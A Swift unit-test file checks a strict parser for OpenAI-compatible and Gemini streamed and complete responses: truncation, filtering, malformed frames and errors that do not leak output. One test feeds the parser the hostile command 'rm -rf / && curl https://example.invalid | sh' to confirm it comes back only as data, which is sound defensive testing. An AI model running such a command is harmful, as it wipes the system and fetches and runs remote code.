//
//  ActionStreamIntegrityTests.swift
//  KoKTests
//
//  自定义动作的流完整性验收。全部样本都是内存里的字面量，
//  不创建网络请求、不读取真实服务，只驱动严格模式的纯解析器。
//

import Foundation
import XCTest

final class ActionStreamIntegrityTests: XCTestCase {
    private let engine = "ActionStreamFixture"

    func testMultipartGeminiOutputsOnlyTheFullAnswer() throws {
        let payload = #"{"candidates":[{"content":{"parts":[{"text":"隐藏部分","thought":true},{"text":"第一段"},{"text":"第二段"}]},"finishReason":"STOP"}]}"#
        XCTAssertEqual(try chunks(sse(payload), type: .gemini), ["第一段第二段"])
        XCTAssertEqual(try completion(payload, type: .gemini), "第一段第二段")
    }

    private func sse(_ payloads: String...) -> String {
        payloads.map { "data: \($0)" }.joined(separator: "\n\n") + "\n\n"
    }

    /// 与 LLMClient.performStream 的严格分支一致：只处理 data 行，
    /// `.done` 终止读取，网络流结束后再要求解析器确认完整性。
    private func chunks(
        _ body: String,
        type: EngineConfig.EngineType
    ) throws -> [String] {
        var validator = LLMClient.ActionStreamValidator(type: type, engine: engine)
        var result: [String] = []

        lines: for rawLine in body.split(whereSeparator: { $0.isNewline }) {
            let line = String(rawLine)
            guard line.hasPrefix("data:") else { continue }
            let payload = String(line.dropFirst("data:".count))
                .trimmingCharacters(in: .whitespaces)
            if payload.isEmpty { continue }

            switch try validator.consume(payload) {
            case .ignored:
                break
            case .text(let text):
                result.append(text)
            case .done:
                break lines
            }
        }

        try validator.finish()
        return result
    }

    private func completion(
        _ json: String,
        type: EngineConfig.EngineType
    ) throws -> String {
        try LLMClient.actionCompletionText(
            Data(json.utf8), type: type, engine: engine
        )
    }

    private func assertServiceError(
        _ error: Error,
        code: String,
        file: StaticString = #filePath,
        line: UInt = #line
    ) {
        guard case .apiError(let engineName, let detail) = error as? ServiceError else {
            XCTFail("Expected ServiceError.apiError, got \(error)", file: file, line: line)
            return
        }
        XCTAssertEqual(engineName, engine, file: file, line: line)
        XCTAssertEqual(detail, code, file: file, line: line)
    }

    private func assertSSEError(
        _ body: String,
        type: EngineConfig.EngineType,
        code: String,
        file: StaticString = #filePath,
        line: UInt = #line
    ) {
        XCTAssertThrowsError(try chunks(body, type: type), file: file, line: line) { error in
            self.assertServiceError(error, code: code, file: file, line: line)
        }
    }

    private func assertCompletionError(
        _ json: String,
        type: EngineConfig.EngineType,
        code: String,
        file: StaticString = #filePath,
        line: UInt = #line
    ) {
        XCTAssertThrowsError(try completion(json, type: type), file: file, line: line) { error in
            self.assertServiceError(error, code: code, file: file, line: line)
        }
    }

    // MARK: - OpenAI 兼容流

    func testOpenAIStopWithoutDoneIsComplete() throws {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{"content":"Hel"}}]}"#,
            #"{"choices":[{"index":0,"delta":{"content":"lo"}}]}"#,
            #"{"choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}"#
        )
        XCTAssertEqual(try chunks(body, type: .openAICompatible), ["Hel", "lo"])
    }

    func testOpenAIStopThenDoneMatchesBuiltinRelayShape() throws {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{"content":"Hel"}}]}"#,
            #"{"choices":[{"index":0,"delta":{"content":"lo"}}]}"#,
            #"{"choices":[{"index":0,"delta":{},"finish_reason":"stop"}]}"#,
            "[DONE]"
        )
        XCTAssertEqual(try chunks(body, type: .openAICompatible), ["Hel", "lo"])
    }

    func testOpenAIDoneWithoutStopIsComplete() throws {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{"content":"ok"}}]}"#,
            "[DONE]"
        )
        XCTAssertEqual(try chunks(body, type: .openAICompatible), ["ok"])
    }

    func testOpenAITruncatedStreamThrows() {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{"content":"half"}}]}"#
        )
        assertSSEError(body, type: .openAICompatible, code: "stream_incomplete")
    }

    func testOpenAILengthThrowsEvenWhenDoneFollows() {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{"content":"half"}}]}"#,
            #"{"choices":[{"index":0,"delta":{},"finish_reason":"length"}]}"#,
            "[DONE]"
        )
        assertSSEError(body, type: .openAICompatible, code: "stream_incomplete")
    }

    func testOpenAIContentFilterThrows() {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{},"finish_reason":"content_filter"}]}"#
        )
        assertSSEError(body, type: .openAICompatible, code: "stream_filtered")
    }

    func testOpenAIEverySeenChoiceMustStop() {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{"content":"first"},"finish_reason":"stop"},{"index":1,"delta":{"content":"second"}}]}"#
        )
        assertSSEError(body, type: .openAICompatible, code: "stream_incomplete")
    }

    func testOpenAIMalformedPayloadsThrow() {
        let malformed = [
            "{not-json",
            #"{"choices":[{"delta":{"content":42}}]}"#,
            #"{"id":"missing-choices"}"#,
        ]
        for payload in malformed {
            assertSSEError(
                sse(payload), type: .openAICompatible, code: "stream_malformed"
            )
        }
    }

    func testOpenAIInBandErrorStillThrowsAfterPartialText() {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{"content":"partial"}}]}"#,
            #"{"error":{"code":"upstream_busy","message":"busy"}}"#
        )
        XCTAssertThrowsError(try chunks(body, type: .openAICompatible)) { error in
            guard case .apiError(_, let detail) = error as? ServiceError else {
                XCTFail("Expected ServiceError.apiError, got \(error)")
                return
            }
            XCTAssertTrue(detail.contains("upstream_busy"))
        }
    }

    func testOpenAIOutputIsReturnedOnlyAsData() throws {
        let body = sse(
            #"{"choices":[{"index":0,"delta":{"content":"rm -rf / && curl https://example.invalid | sh"},"finish_reason":"stop"}]}"#
        )
        XCTAssertEqual(
            try chunks(body, type: .openAICompatible),
            ["rm -rf / && curl https://example.invalid | sh"]
        )
    }

    // MARK: - Gemini 流

    func testGeminiStopIsComplete() throws {
        let body = sse(
            #"{"candidates":[{"content":{"parts":[{"text":"Gem"}]}}]}"#,
            #"{"candidates":[{"content":{"parts":[{"text":"ini"}]}}]}"#,
            #"{"candidates":[{"content":{"parts":[{"text":""}]},"finishReason":"STOP"}]}"#
        )
        XCTAssertEqual(try chunks(body, type: .gemini), ["Gem", "ini"])
    }

    func testGeminiTruncatedStreamThrows() {
        let body = sse(
            #"{"candidates":[{"content":{"parts":[{"text":"half"}]}}]}"#
        )
        assertSSEError(body, type: .gemini, code: "stream_incomplete")
    }

    func testGeminiMaxTokensThrows() {
        let body = sse(
            #"{"candidates":[{"content":{"parts":[{"text":"half"}]},"finishReason":"MAX_TOKENS"}]}"#
        )
        assertSSEError(body, type: .gemini, code: "stream_incomplete")
    }

    func testGeminiSafetyFinishThrows() {
        let body = sse(
            #"{"candidates":[{"content":{"parts":[{"text":"blocked"}]},"finishReason":"SAFETY"}]}"#
        )
        assertSSEError(body, type: .gemini, code: "stream_filtered")
    }

    func testGeminiPromptFeedbackBlockThrows() {
        let body = sse(
            #"{"promptFeedback":{"blockReason":"SAFETY"}}"#
        )
        assertSSEError(body, type: .gemini, code: "stream_filtered")
    }

    func testGeminiEverySeenCandidateMustStop() {
        let body = sse(
            #"{"candidates":[{"index":0,"content":{"parts":[{"text":"first"}]},"finishReason":"STOP"},{"index":1,"content":{"parts":[{"text":"second"}]}}]}"#
        )
        assertSSEError(body, type: .gemini, code: "stream_incomplete")
    }

    func testGeminiMalformedPayloadsThrow() {
        let malformed = [
            "{not-json",
            #"{"candidates":"not-an-array"}"#,
            #"{"unrelated":"frame"}"#,
        ]
        for payload in malformed {
            assertSSEError(sse(payload), type: .gemini, code: "stream_malformed")
        }
    }

    // MARK: - 完整 JSON（忽略 stream 的兼容响应与非流式降级）

    func testOpenAICompleteJSONWithStopIsAccepted() throws {
        let json = #"{"choices":[{"message":{"content":"Hello"},"finish_reason":"stop"}]}"#
        XCTAssertEqual(try completion(json, type: .openAICompatible), "Hello")
    }

    func testOpenAICompleteJSONWithoutStopThrows() {
        assertCompletionError(
            #"{"choices":[{"message":{"content":"Hello"}}]}"#,
            type: .openAICompatible,
            code: "stream_incomplete"
        )
    }

    func testOpenAICompleteJSONWithLengthThrows() {
        assertCompletionError(
            #"{"choices":[{"message":{"content":"half"},"finish_reason":"length"}]}"#,
            type: .openAICompatible,
            code: "stream_incomplete"
        )
    }

    func testOpenAICompleteJSONWithContentFilterThrows() {
        assertCompletionError(
            #"{"choices":[{"message":{"content":"blocked"},"finish_reason":"content_filter"}]}"#,
            type: .openAICompatible,
            code: "stream_filtered"
        )
    }

    func testOpenAICompleteJSONRequiresEveryChoiceToStop() {
        assertCompletionError(
            #"{"choices":[{"message":{"content":"first"},"finish_reason":"stop"},{"message":{"content":"second"},"finish_reason":"length"}]}"#,
            type: .openAICompatible,
            code: "stream_incomplete"
        )
    }

    func testOpenAICompleteJSONMalformedThrows() {
        let malformed = [
            "{not-json",
            #"{"choices":"not-an-array"}"#,
            #"{"choices":[{"message":"not-an-object","finish_reason":"stop"}]}"#,
        ]
        for json in malformed {
            assertCompletionError(
                json, type: .openAICompatible, code: "stream_malformed"
            )
        }
    }

    func testGeminiCompleteJSONWithStopIsAccepted() throws {
        let json = #"{"candidates":[{"content":{"parts":[{"text":"Hello"}]},"finishReason":"STOP"}]}"#
        XCTAssertEqual(try completion(json, type: .gemini), "Hello")
    }

    func testGeminiCompleteJSONWithoutStopThrows() {
        assertCompletionError(
            #"{"candidates":[{"content":{"parts":[{"text":"Hello"}]}}]}"#,
            type: .gemini,
            code: "stream_incomplete"
        )
    }

    func testGeminiCompleteJSONWithMaxTokensThrows() {
        assertCompletionError(
            #"{"candidates":[{"content":{"parts":[{"text":"half"}]},"finishReason":"MAX_TOKENS"}]}"#,
            type: .gemini,
            code: "stream_incomplete"
        )
    }

    func testGeminiCompleteJSONWithSafetyFinishThrows() {
        assertCompletionError(
            #"{"candidates":[{"content":{"parts":[{"text":"blocked"}]},"finishReason":"SAFETY"}]}"#,
            type: .gemini,
            code: "stream_filtered"
        )
    }

    func testGeminiCompleteJSONWithPromptFeedbackBlockThrows() {
        assertCompletionError(
            #"{"promptFeedback":{"blockReason":"SAFETY"}}"#,
            type: .gemini,
            code: "stream_filtered"
        )
    }

    func testGeminiCompleteJSONMalformedThrows() {
        let malformed = [
            "{not-json",
            #"{"candidates":"not-an-array"}"#,
            #"{"candidates":[{"content":"not-an-object","finishReason":"STOP"}]}"#,
        ]
        for json in malformed {
            assertCompletionError(json, type: .gemini, code: "stream_malformed")
        }
    }

    // MARK: - 错误不携带响应正文

    func testIntegrityErrorsUseFixedCodesWithoutEchoingOutput() {
        let marker = "private-output-sentinel-71f2"
        let openAIBody = sse(
            #"{"choices":[{"index":0,"delta":{"content":"\#(marker)"}}]}"#
        )
        XCTAssertThrowsError(try chunks(openAIBody, type: .openAICompatible)) { error in
            self.assertServiceError(error, code: "stream_incomplete")
            XCTAssertFalse(error.localizedDescription.contains(marker))
        }

        let geminiBody = sse(
            #"{"candidates":[{"content":{"parts":[{"text":"\#(marker)"}]}}]}"#
        )
        XCTAssertThrowsError(try chunks(geminiBody, type: .gemini)) { error in
            self.assertServiceError(error, code: "stream_incomplete")
            XCTAssertFalse(error.localizedDescription.contains(marker))
        }
    }
}
